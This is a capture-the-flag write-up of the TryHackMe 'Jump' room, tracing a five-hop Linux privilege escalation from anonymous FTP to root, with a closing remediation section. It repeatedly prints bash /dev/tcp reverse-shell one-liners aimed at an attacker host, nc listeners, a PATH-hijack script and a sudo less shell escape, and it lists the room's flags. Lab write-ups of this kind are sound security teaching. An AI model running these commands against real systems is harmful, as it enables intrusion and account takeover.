<div align="center">

<img src="assets/banner.svg" alt="Six isometric stepping stones rising from anonymous to root" width="100%"/>

# TryHackMe: Jump (Linux Privilege Escalation): Write-up

**Five hops, four service accounts, one chain of misplaced trust: anonymous FTP to root**

![room](https://img.shields.io/badge/room-Jump-c8ff3a?style=for-the-badge&labelColor=0b0a1f)
![flags](https://img.shields.io/badge/flags-5%20of%205-ff3f9e?style=for-the-badge&labelColor=0b0a1f)
![category](https://img.shields.io/badge/category-Linux%20Privilege%20Escalation-38d8ff?style=flat-square&labelColor=0b0a1f)
![chain](https://img.shields.io/badge/FTP%20%E2%86%92%20cron%20%E2%86%92%20PATH%20%E2%86%92%20sudo%20%E2%86%92%20less-efeaff?style=flat-square&labelColor=0b0a1f)

</div>

**Room:** [TryHackMe | Jump](https://tryhackme.com/room/jump)
**Category:** Linux Privilege Escalation
**Attack path:** `anonymous FTP → recon_user → dev_user → monitor_user → ops_user → root`

> [!IMPORTANT]
> **The whole chain in one line:** every hop is the same trick. An account writes into a file or rule, and a stronger account runs it: cron runs the FTP drop, a job runs `backup.sh`, systemd runs the first `ps` in its PATH, sudo runs a script that calls a file we own, and sudo runs `less` as root.

> [!NOTE]
> **About the images.** Every step is shown with a real terminal screenshot from the session, in order. Three of them (`00_flag2_dev_user.png`, `09a_healthcheck_service_path.png`, `15a_ops_sudo_l_less.png`) were reconstructed from the actual command output, because it was captured as text and not as a screenshot at that moment. They are drawn in the same terminal style as the others, and their captions say so. No command, output or flag shown anywhere was altered. The coloured figures in `assets/` are drawings made by `assets/make_assets.py` from the facts in this write-up.

## Scenario

A misconfigured internal automation pipeline runs on a Linux server. Recon scripts, development backups, monitoring jobs, and deployment tasks are chained across four service accounts, and every stage trusts the one before it a little too much. The goal is to abuse each trust boundary in turn and walk the chain from anonymous access all the way to root.

| # | User | Mechanism |
|---|------|-----------|
| 1 | `recon_user` | Anonymous FTP upload → cron auto-executes dropped script |
| 2 | `dev_user` | World-writable `backup.sh` executed by `dev_user` |
| 3 | `monitor_user` | PATH hijack of a `systemd` service running `healthcheck` |
| 4 | `ops_user` | `sudo` rule lets `monitor_user` run a deploy script owned by `monitor_user`, as `ops_user` |
| 5 | `root` | `sudo` rule lets `ops_user` run `less` as root → shell escape (GTFOBins) |

<div align="center">
<img src="assets/handoff-rows.svg" alt="Five rows: who writes, the weak spot, who runs it" width="100%"/>
</div>

> **Figure 1.** The five hops as five rows. On each row the account on the left writes into the weak spot in the middle, and the account on the right runs it. The account on the right of one row is the account on the left of the next, so each hop hands the next one a stronger identity. The coloured chips match the stepping stones of the banner.

---

## 1. Recon

```bash
nmap -sC -sV <TARGET_IP>
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx  2 115  123  4096  incoming [NSE: writeable]
|_drwxr-xr-x  4 115  123  4096  pub
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu
```

FTP allows anonymous login, and `incoming/` is world-writable. That is the way in.

---

## 2. `recon_user`: anonymous FTP + cron auto-execution

A text file in the FTP root explains that anything dropped into `incoming/` is picked up and executed automatically by a cron job. A reverse shell script was staged locally and uploaded through FTP.

**Reverse shell payload** (`/tmp/recon_shell.sh`):
```bash
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

Listener:
```bash
nc -lvnp 4444
```

<div align="center">
<img src="assets/ftp-drop.svg" alt="The AttackBox uploads a 55 byte script through anonymous FTP into incoming, cron runs it, and a reverse shell returns" width="100%"/>
</div>

> **Figure 2.** The whole first hop in one picture. The AttackBox puts the script into `incoming/` (a drop box with `drwxrwxrwx`), cron on the target runs everything it finds there, and the reverse shell comes back to the listener on port 4444. The strip at the bottom counts the payload: 12 bytes for the shebang line plus 43 bytes for the reverse shell line make 55 bytes, the same number `ftp` printed after the upload. The `bash: no job control` warning shows that this is a raw shell with no terminal, which matters again at the last hop.

![Listener on port 4444](images/01_listener_4444.png)

> **Figure 3.** `nc -lvnp 4444` on the AttackBox (`root@ip-10-128-116-8`) prints `Listening on 0.0.0.0 4444`. The listener has to be waiting before the cron job runs the script.

Script created locally:

![recon_shell.sh created](images/02_recon_shell_script.png)

> **Figure 4.** Two windows. On the left the listener waits on 4444. On the right `cat > /tmp/recon_shell.sh << 'EOF'` writes the two payload lines: the shebang and the `bash -i >& /dev/tcp/10.128.116.8/4444 0>&1` reverse shell.

Anonymous FTP login:

![FTP anonymous login](images/03_ftp_anon_login.png)

> **Figure 5.** The payload is created and the FTP session starts in one terminal: `ftp 10.128.178.18` shows the banner `220 (vsFTPd 3.0.5)`, the name `anonymous` is accepted with any password, and the server answers `230 Login successful.` in binary mode.

Upload into the writable `incoming/` directory:
```
ftp> cd incoming
ftp> put /tmp/recon_shell.sh recon_shell.sh
```

![FTP upload complete](images/04_ftp_upload_complete.png)

> **Figure 6.** `cd incoming` gives `250 Directory successfully changed.` and the `put` ends with `226 Transfer complete.` and `55 bytes sent`. The file is now sitting in the drop box.

Within seconds, the pipeline's cron job executes every file in `incoming/`, and the listener catches a shell:

![recon_user shell received](images/05_recon_user_shell.png)

> **Figure 7.** Left: `Connection received on 10.128.178.18 38816` and the prompt `recon_user@tryhackme-2404:~$`. Right: the FTP window shows the upload was run twice (two `put` commands, both 55 bytes, passive ports 60756 and 64435), and a `cat ~/flag.txt` typed into the FTP prompt by mistake, which answers `?Invalid command.`

**Flag 1 (`recon_user`):**
```bash
cat ~/flag.txt
```

![Flag 1 - recon_user](images/06_flag1_recon_user.png)

> **Figure 8.** The same listener window, now with `cat ~/flag.txt` run inside the reverse shell. The first flag is printed in the terminal.

```
THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}
```

---

## 3. `dev_user`: world-writable backup script

Enumeration from `recon_user` turns up `/opt/dev/backup.sh`, owned by `dev_user` but writable by the group `recon_user` belongs to:

```bash
ls -la /opt/dev/backup.sh
# -rwxrwxr-x 1 dev_user dev_user 60 ... /opt/dev/backup.sh
```

This script is picked up by another scheduled job and run as `dev_user`. Overwriting it with a reverse shell is enough:

```bash
echo '#!/bin/bash' > /opt/dev/backup.sh
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/5555 0>&1' >> /opt/dev/backup.sh
```

![backup.sh overwritten with reverse shell](images/07_backup_sh_overwrite.png)

> **Figure 9.** Inside the `recon_user` shell (the first flag is still visible above). The first `echo` with a single `>` replaces the whole file with the shebang, and the second `echo` with `>>` appends the reverse shell line pointing at port 5555.

A minute or two later, the scheduled job executes the trojaned script as `dev_user`:

![dev_user shell received](images/08_dev_user_shell.png)

> **Figure 10.** A second listener, `nc -lvnp 5555` (second tab), receives `Connection received on 10.128.178.18 47360` and the prompt changes to `dev_user@tryhackme-2404:~$`.

**Flag 2 (`dev_user`):**
```bash
cat ~/flag.txt
```

![Flag 2 - dev_user](images/00_flag2_dev_user.png)

> **Figure 11.** `cat ~/flag.txt` as `dev_user` prints the second flag. This image was reconstructed from the real command output, in the same terminal style (see the note at the top).

```
THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}
```

---

## 4. `monitor_user`: PATH hijack via a vulnerable systemd service

Searching for anything tied to the hostname `monitor_user` or to `healthcheck` turns up a service and a timer:

```bash
grep -rl healthcheck /etc 2>/dev/null
cat /etc/systemd/system/healthcheck.service /etc/systemd/system/healthcheck.timer
```

![healthcheck.service / timer — vulnerable PATH](images/09a_healthcheck_service_path.png)

> **Figure 12.** `grep -rl healthcheck /etc` finds `healthcheck.service` and `healthcheck.timer`. The two highlighted lines are the finding: `User=monitor_user` and `Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin`. The timer starts 30 seconds after boot (`OnBootSec=30`) and then every minute (`OnUnitActiveSec=60`). Reconstructed from the real command output.

The key line:

```
[Service]
User=monitor_user
Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin
ExecStart=/usr/local/bin/healthcheck
```

`healthcheck` itself just loops calling `ps` with no absolute path:

```bash
#!/bin/bash
while true; do
  ps aux | grep -v grep
  sleep 5
done
```

Because `/opt/dev/bin` comes first in `monitor_user`'s `PATH`, and that directory is writable by `dev_user`, dropping a fake `ps` binary there hijacks the service's next execution:

```bash
echo '#!/bin/bash' > /opt/dev/bin/ps
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/6666 0>&1' >> /opt/dev/bin/ps
chmod +x /opt/dev/bin/ps
```

<div align="center">
<img src="assets/path-hijack.svg" alt="The unit file, the script, three folders searched in order, and the file before and after" width="100%"/>
</div>

> **Figure 13.** Why the fake file wins. The shell looks for `ps` in the PATH folders from left to right and stops at the first match, so the file in `/opt/dev/bin` is found before the real one. The folder belongs to `dev_user`, which is why `dev_user` can plant it. The cards at the bottom use numbers from the screenshots: the `ps` file already existed as a 62 byte file without the execute bit (`-rw-rw-r--`), and after the two `echo` commands and `chmod +x` it is 55 bytes (`-rwxrwxr-x`). The process list shows the service as PID 602, the fake `ps` as PID 2187 and the reverse shell `bash -i` as PID 2189, all owned by `monitor_user`.

![PATH hijack commands and monitor_user shell received](images/09_path_hijack_monitor_shell.png)

> **Figure 14.** Left, as `dev_user`: `ls -ld /opt/dev/bin; ls -la /opt/dev/bin` shows the folder is `drwxr-xr-x dev_user dev_user` and holds the old `ps` (62 bytes, no execute bit). Then the two `echo` commands and `chmod +x`. Right: `nc -lvnp 6666` receives `Connection received on 10.128.178.18 42364` and the prompt `monitor_user@tryhackme-2404:/$`.

**Flag 3 (`monitor_user`):**
```bash
cat /home/monitor_user/flag.txt
```

![Flag 3 - monitor_user](images/10_flag3_monitor_user.png)

> **Figure 15.** `cat /home/monitor_user/flag.txt` in the new shell on port 6666 prints the third flag.

```
THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}
```

---

## 5. `ops_user`: abusing a `sudo` deploy script

`monitor_user`'s `sudo` rights are checked next:

```bash
sudo -l
cat /opt/app/deploy_helper.sh
```

![monitor_user sudo -l — deploy.sh as ops_user](images/11_monitor_sudo_l_deploy.png)

> **Figure 16.** `sudo -l; cat /opt/app/deploy_helper.sh; grep -rl deploy ...` as `monitor_user`. The sudo defaults include `use_pty` and `env_keep+=LESS`. The rule is `(ops_user) NOPASSWD: /usr/local/bin/deploy.sh`. The helper script is only two `echo` lines (`[+] Deploy helper running`, `[+] Syncing application files`) and a `sleep 2`.

```
User monitor_user may run the following commands on tryhackme-2404:
    (ops_user) NOPASSWD: /usr/local/bin/deploy.sh
```

`/usr/local/bin/deploy.sh` just `cd`s into `/opt/app` and runs `./deploy_helper.sh` — and `deploy_helper.sh` is owned by `monitor_user`, i.e. writable by the account we already hold. Overwriting it and re-running the sudo rule gets code execution as `ops_user`.

> A brief hiccup here: an earlier reverse-shell process from the PATH-hijack step stayed stuck mid-execution (it never returns, so the `healthcheck` loop never re-ran), so a second listener needed a nudge before a fresh `monitor_user` connection came back:

![Reconnecting the monitor_user shell](images/12_monitor_shell_reconnect.png)

> **Figure 17.** The stuck process, seen from both sides. Left, as `dev_user`: `ps aux | grep healthcheck` and `ps aux | grep monitor` list the service (PID 602), the fake `ps` (PID 2187, `/bin/bash /opt/dev/bin/ps aux`) and its `bash -i` (PID 2189), and the fake `ps` file is `-rwxrwxr-x 55`. Right, in the `monitor_user` shell: a stray `nc -lvnp 7777` is started on the target and stopped with `^C`, then a new `nc -lvnp 6666` on the AttackBox receives `Connection received on 10.128.178.18 55768`, a fresh `monitor_user` shell.

With a working `monitor_user` shell again, `deploy_helper.sh` was replaced:

```bash
echo '#!/bin/bash' > /opt/app/deploy_helper.sh
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/8888 0>&1' >> /opt/app/deploy_helper.sh
```

![deploy_helper.sh overwritten](images/13_deploy_helper_overwrite.png)

> **Figure 18.** Left: a third listener, `nc -lvnp 8888`, waits. Right, in the `monitor_user` shell: `sudo -u ops_user /usr/local/bin/deploy.sh` prints the two `[+]` lines of the original helper, which shows the rule works without a password. Then `deploy_helper.sh` is overwritten with the shebang (the first `echo` line was typed twice, which does no harm) and the reverse shell line for port 8888. The last `sudo -u ops_user ...` line is the trigger.

Triggering it:
```bash
sudo -u ops_user /usr/local/bin/deploy.sh
```

![ops_user shell received](images/14_ops_user_shell.png)

> **Figure 19.** The listener on 8888 gets `Connection received on 10.128.178.18 46880` and the prompt `ops_user@tryhackme-2404:/opt/app$`. On the right, the `monitor_user` window ends on the `sudo -u ops_user ...` command, which stays busy because the script it runs is now the reverse shell.

**Flag 4 (`ops_user`):**
```bash
cat /home/ops_user/flag.txt
```

![Flag 4 - ops_user](images/15_flag4_ops_user.png)

> **Figure 20.** `cat /home/ops_user/flag.txt` in the port 8888 shell prints the fourth flag.

```
THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}
```

---

## 6. `root`: GTFOBins shell escape via `less`

`ops_user`'s `sudo` rights:

```bash
sudo -l
```

![ops_user sudo -l — less as root, NOPASSWD](images/15a_ops_sudo_l_less.png)

> **Figure 21.** `sudo -l; id` as `ops_user` (`uid=1004`). The sudo defaults again keep the `LESS` variable (`env_keep+=LESS`), and the only rule is `(root) NOPASSWD: /usr/bin/less`. Reconstructed from the real command output.

```
User ops_user may run the following commands on tryhackme-2404:
    (root) NOPASSWD: /usr/bin/less
```

`less` is a classic [GTFOBins](https://gtfobins.github.io/gtfobins/less/) entry: run as root with no password, it drops into a root shell with `!`. The raw `/dev/tcp` reverse shell wasn't a full TTY, so `less` first just dumped the file and exited (reading the pager's own `LESS` env override and a missing PTY both got in the way). Spawning a PTY with Python fixed that:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
sudo /usr/bin/less /etc/hosts
```

Inside `less`:
```
!/bin/bash
```

![less shell escape → root](images/16_less_escape_root.png)

> **Figure 22.** The escape. The exact line in the screenshot is `LESS='' sudo /usr/bin/less /etc/hosts`: it blanks the kept `LESS` variable before starting the pager. The pager warns `terminal is not fully functional` and waits at `Press RETURN to continue`, where `!/bin/bash` is typed. The prompt changes from `ops_user@...` to `root@tryhackme-2404:/opt/app#`.

**Flag 5 (root):**
```bash
cat /root/flag.txt
```

![Flag 5 - root](images/17_flag5_root.png)

> **Figure 23.** `cat /root/flag.txt` in the root shell prints the last flag.

```
THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}
```

<div align="center">
<img src="assets/sudo-hops.svg" alt="The deploy script sudo rule and the less sudo rule side by side" width="100%"/>
</div>

> **Figure 24.** The two sudo hops side by side, with the values from the screenshots. Top: the `deploy.sh` rule, the helper script before and after the overwrite, and the `ops_user` shell (`uid=1004`) with flag 4. Bottom: the `less` rule, the pager as it looked in the screenshot with `!/bin/bash` typed at the prompt, and the root result with flag 5. The note at the bottom repeats the two tricks that were needed: blank the kept `LESS` variable, and spawn a PTY first.

---

## The five connections together

<div align="center">
<img src="assets/patch-panel.svg" alt="A patch panel of listener ports joined by coloured cables to the shells of each account" width="100%"/>
</div>

> **Figure 25.** Every shell in this write-up arrived on its own listener port, and the numbers come from the screenshots: 4444 for `recon_user` (connection from port 38816), 5555 for `dev_user` (47360), 6666 for `monitor_user` (42364, and again 55768 after the reconnect), and 8888 for `ops_user` (46880). The grey row is the stray listener on port 7777 that was started on the target and interrupted. The last hop has no listener of its own: `less` runs inside the `ops_user` shell.

---

## All flags

| User | Flag |
|------|------|
| `recon_user` | `THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}` |
| `dev_user` | `THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}` |
| `monitor_user` | `THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}` |
| `ops_user` | `THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}` |
| `root` | `THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}` |

---

## Root cause & remediation

- **Anonymous, world-writable FTP** paired with a cron job that blindly executes anything dropped into it is an auto-exploit pipeline. Disable anonymous write access; never auto-execute untrusted files.
- **World-writable scripts invoked by automation** (`backup.sh`, `deploy_helper.sh`) let a lower-privileged account escalate simply by editing a file a higher-privileged job will run. Automation scripts should be owned and only writable by the account that runs them, never by an earlier stage in the pipeline.
- **A relative `PATH` beginning with an attacker-writable directory** (`Environment=PATH=/opt/dev/bin:...` in the systemd unit) let `dev_user` hijack `monitor_user`'s `ps`. Services should call binaries by absolute path and never prepend a directory a lower-privileged account can write to.
- **Overly broad `sudo` rules** (`NOPASSWD: /usr/local/bin/deploy.sh` and `NOPASSWD: /usr/bin/less`) let privilege escalate twice more. `sudo` rules should target scripts/binaries that cannot be modified or abused by the grantee — `less`, `vi`, `find`, `awk`, and similar are documented GTFOBins shell-escape risks and should never be reachable via `NOPASSWD` sudo.
- Across every stage: **least privilege and ownership hygiene** (no service runs code it doesn't own or fully control) would have broken this entire chain at step one.

---

### About the images

Every step above is illustrated with a real terminal screenshot from the session, in order. Three steps (`00_flag2_dev_user.png`, `09a_healthcheck_service_path.png`, `15a_ops_sudo_l_less.png`) were reconstructed from the actual command output — captured as text rather than a screenshot in the moment — in the same terminal style as the rest, so the write-up reads consistently end to end. No command, output, or flag shown anywhere in this document was altered.

> [!WARNING]
> The techniques here were used only against the TryHackMe lab machine of this room. The lab addresses (`10.128.x.x`) are temporary and change on every restart. Do not use these steps against systems you do not have permission to test.

---

<div align="center">

**exploitcartel ⚡ one writable file at a time**

</div>
